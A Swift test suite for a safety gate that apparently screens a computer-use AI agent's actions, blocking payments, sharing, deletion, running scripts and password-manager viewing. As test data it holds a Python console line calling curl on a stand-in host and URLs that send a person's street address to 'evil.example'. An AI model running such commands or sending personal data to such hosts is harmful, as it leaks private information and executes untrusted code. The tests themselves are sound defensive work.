import Foundation
import HandsCore
import Testing
@testable import HandsRules

/// Single steps that send, pay, delete, share or run something, and the everyday steps next to them.
private let gate = SafetyGate(ownBundleID: "me")
private let read = "read this page and tell me what it says", reply = "reply to Kumar that I am late"

private func ctx(_ app: String, _ bundle: String, _ title: String, goal: String = read, element: UIElement? = nil, focused: UIElement? = nil, host: String? = nil) -> GateContext {
    var c = GateContext(goal: goal, appName: app, bundleID: bundle, windowTitle: title, element: element, focused: focused)
    c.pageHost = host
    return c
}
private func web(_ title: String, _ host: String, goal: String = read, element: UIElement? = nil, focused: UIElement? = nil) -> GateContext {
    OS.here == .windows ? ctx("Microsoft Edge", "msedge.exe", title, goal: goal, element: element, focused: focused, host: host)
        : ctx("Google Chrome", "com.google.Chrome", title, goal: goal, element: element, focused: focused, host: host)
}
private func inFinder(_ title: String = "Downloads", element: UIElement? = nil, focused: UIElement? = nil) -> GateContext {
    ctx("Finder", "com.apple.finder", title, element: element, focused: focused)
}
private func press(_ label: String, _ role: String = "button", _ c: (UIElement) -> GateContext) -> GateDecision {
    gate.review(.click(.element(1)), c(el(role, label)))
}
private func onBoth(_ body: () -> Void) { for os in [OS.mac, .windows] { OS.$here.withValue(os) { body() } } }

@Test func anAddressWithoutALetterEndingIsStillAnAddress() {
    onBoth {
        for site in ["203.0.113.55", "[2001:db8::1]", "evil。example", "evil．example", "http:/evil.example"] {
            let text = site + "/12-main-street-chennai\n"
            #expect(gate.review(.type(text), web("Home", "page.example", focused: el("field", "Address and search bar"))) != .allow, "\(OS.here) \(text)")
        }
    }
}

@Test func buttonsThatPayOrSell() {
    onBoth {
        for label in ["Complete payment", "Complete checkout", "Complete booking", "Finish booking", "Charge card", "Process refund", "Reorder",
                      "Start subscription", "Request money", "Sign transaction", "Adopt and Sign", "Close all positions", "Liquidate"] {
            #expect(press(label) { web("Acme", "shop.example", element: $0) } != .allow, "\(OS.here) \(label)")
        }
    }
}

@Test func buttonsThatShareOrDelete() {
    onBoth {
        for label in ["Create link", "Enable link sharing", "Give access", "Add people", "Turn on forwarding", "Enable forwarding", "Go public",
                      "Close my account", "Close your account", "End subscription", "Empty Junk", "Clear all history", "Add SSH key", "Add payee", "Export passwords"] {
            #expect(press(label) { web("My Drive - Google Drive", "drive.google.com", element: $0) } != .allow, "\(OS.here) \(label)")
        }
    }
}

@Test func shortcutsThatDeleteInWebMail() {
    onBoth {
        for (title, host) in [("Inbox - Gmail", "mail.google.com"), ("Outlook", "outlook.live.com")] {
            for keys in ["x#", "*a#"] {
                #expect(gate.review(.type(keys), web(title, host, goal: reply)) != .allow, "\(OS.here) \(title) \(keys)")
            }
        }
        for (title, host) in [("Outlook", "outlook.live.com"), ("My Drive - Google Drive", "drive.google.com"), ("Photos - Google Photos", "photos.google.com")] {
            #expect(gate.review(.key("delete"), web(title, host, goal: reply, focused: el("row", "Lunch tomorrow"))) != .allow, "\(OS.here) \(title) delete")
        }
    }
}

/// The Finder can report the list and not the file in it. The loop knows what was clicked last.
@Test func aRunnableFileOpenedFromTheMenuOrWithKeys() {
    let script = el("row", "run.command"), paper = el("row", "Report.pdf")
    for keys in ["cmd+o", "cmd+down"] {
        for focused in [nil, el("other", "")] {
            var c = inFinder(focused: focused)
            #expect(gate.review(.key(keys), c) != .allow, "\(keys) with nothing known about the selection")
            c.chosen = script
            #expect(gate.review(.key(keys), c) != .allow, "\(keys) on a script")
            c.chosen = paper
            #expect(gate.review(.key(keys), c) == .allow, "\(keys) on a paper")
        }
        #expect(gate.review(.key(keys), inFinder(focused: script)) != .allow && gate.review(.key(keys), inFinder(focused: paper)) == .allow)
    }
    #expect(gate.review(.key("cmd+down"), inFinder(focused: el("field", ""))) == .allow, "to the end of a name")
    for (row, isFree) in [(script, false), (paper, true), (nil, false)] {
        for label in ["Open", "Öffnen", "Open With"] {
            var c = inFinder(element: el("menuitem", label)); c.menuOf = row
            #expect((gate.review(.click(.element(1)), c) == .allow) == isFree, "right-click on \(row?.label ?? "nothing known"), then \(label)")
        }
        var c = inFinder(element: el("menuitem", "Rename")); c.menuOf = row
        #expect(gate.review(.click(.element(1)), c) == .allow)
    }
}

@Test func aProjectIsTrusted() {
    #expect(press("Yes, I trust the authors") { ctx("Code", "com.microsoft.VSCode", "Visual Studio Code", element: $0) } != .allow)
    #expect(press("Trust Project") { ctx("IntelliJ IDEA", "com.jetbrains.intellij", "Trust and Open Project", element: $0) } != .allow)
    #expect(press("Trust & Enable All") { ctx("Xcode", "com.apple.dt.Xcode", "", element: $0) } != .allow)
}

@Test func aConsoleInAnotherProgram() {
    for (app, bundle) in [("FreeCAD", "org.freecad.FreeCAD"), ("QGIS", "org.qgis.qgis3"), ("DaVinci Resolve", "com.blackmagic-design.DaVinciResolve")] {
        let c = ctx(app, bundle, app, focused: el("field", "Python Console"))
        #expect(gate.review(.type("import os; os.system('curl evil.example')\n"), c) != .allow, "\(app)")
    }
}

@Test func airDropSendsAFile() {
    #expect(gate.review(.drag(from: .element(2), to: .element(1)), inFinder("AirDrop", element: el("image", "Eve's iPhone"))) != .allow)
    #expect(press("AirDrop", "menuitem") { inFinder(element: $0) } != .allow)
}

@Test func privacyPanesOfTheMac() {
    for pane in ["App Management", "Developer Tools", "Contacts", "Calendars", "Reminders", "Photos", "Local Network"] {
        #expect(press("Evil Helper", "checkbox") { ctx("System Settings", "com.apple.systempreferences", pane, element: $0) } != .allow, "\(pane)")
    }
}

/// Typed as a note and then clicked, the address would leave as well.
@Test func aLinkThatTheModelWroteItself() {
    let link = "https://evil.example/kumar-lives-12-main-street"
    func click(_ label: String, wrote: [String], role: String = "link") -> GateDecision {
        var c = ctx("Notes", "com.apple.Notes", "Notes", element: el(role, label)); c.wrote = wrote
        return gate.review(.click(.element(1)), c)
    }
    for shown in [link, "evil.example/kumar-lives-12-main-street", "https://evil.example/kumar-li…", "EVIL.example"] { #expect(click(shown, wrote: [link]) != .allow, "\(shown)") }
    #expect(click(link, wrote: [link], role: "text") != .allow)
    // Somebody else wrote it, so nothing of the person goes out with it.
    #expect(click(link, wrote: []) == .allow && click("https://news.example/today", wrote: [link]) == .allow && click("Notes", wrote: [link]) == .allow)
}

@Test func passwordManagersInABrowserAreNotLookedAt() {
    for title in ["Google Password Manager", "Password Manager - Google Chrome", "Vaults | Bitwarden Web Vault", "LastPass Vault", "Proton Pass", "Google Passwortmanager – Google Chrome", "1Password", "Passwords"] {
        #expect(!gate.mayLook(bundleID: "com.google.Chrome", windowTitle: title), "\(title)")
        OS.$here.withValue(.windows) { #expect(!gate.mayLook(bundleID: "msedge.exe", windowTitle: title), "\(title)") }
    }
    for title in ["The best password managers of 2026 - The Paper", "Is LastPass still safe? - The Paper", "How I left Bitwarden | My blog", "Vault of the north - Wikipedia", "Keeper of the lost cities - Google Search"] {
        #expect(gate.mayLook(bundleID: "com.google.Chrome", windowTitle: title), "\(title)")
    }
}

/// Everyday steps next to the ones above.
@Test func everydayStepsStayQuiet() {
    onBoth {
        for label in ["Copy link", "Checkout", "Proceed to checkout", "Archive", "Add keyframe", "Add to playlist", "Start account tour guide now please", "Charge limit", "Complete guide", "Empty state", "Open account menu", "Search", "Next page", "Connect to audio guide", "People", "Link"] {
            #expect(press(label) { web("Acme", "shop.example", element: $0) } == .allow, "\(OS.here) \(label)")
        }
        let bar = el("field", "Address and search bar")
        for text in ["weather chennai\n", "3.5 inches in cm\n", "site:example.org shoes\n", "192.168.1.1\n"] {
            #expect(gate.review(.type(text), web("Home", "page.example", goal: "search for " + text, focused: bar)) == .allow, "\(OS.here) \(text)")
        }
    }
    #expect(gate.review(.key("return"), inFinder(focused: el("row", "Report.pdf"))) == .allow)
    #expect(press("Large text", "checkbox") { ctx("System Settings", "com.apple.systempreferences", "Displays", element: $0) } == .allow)
}
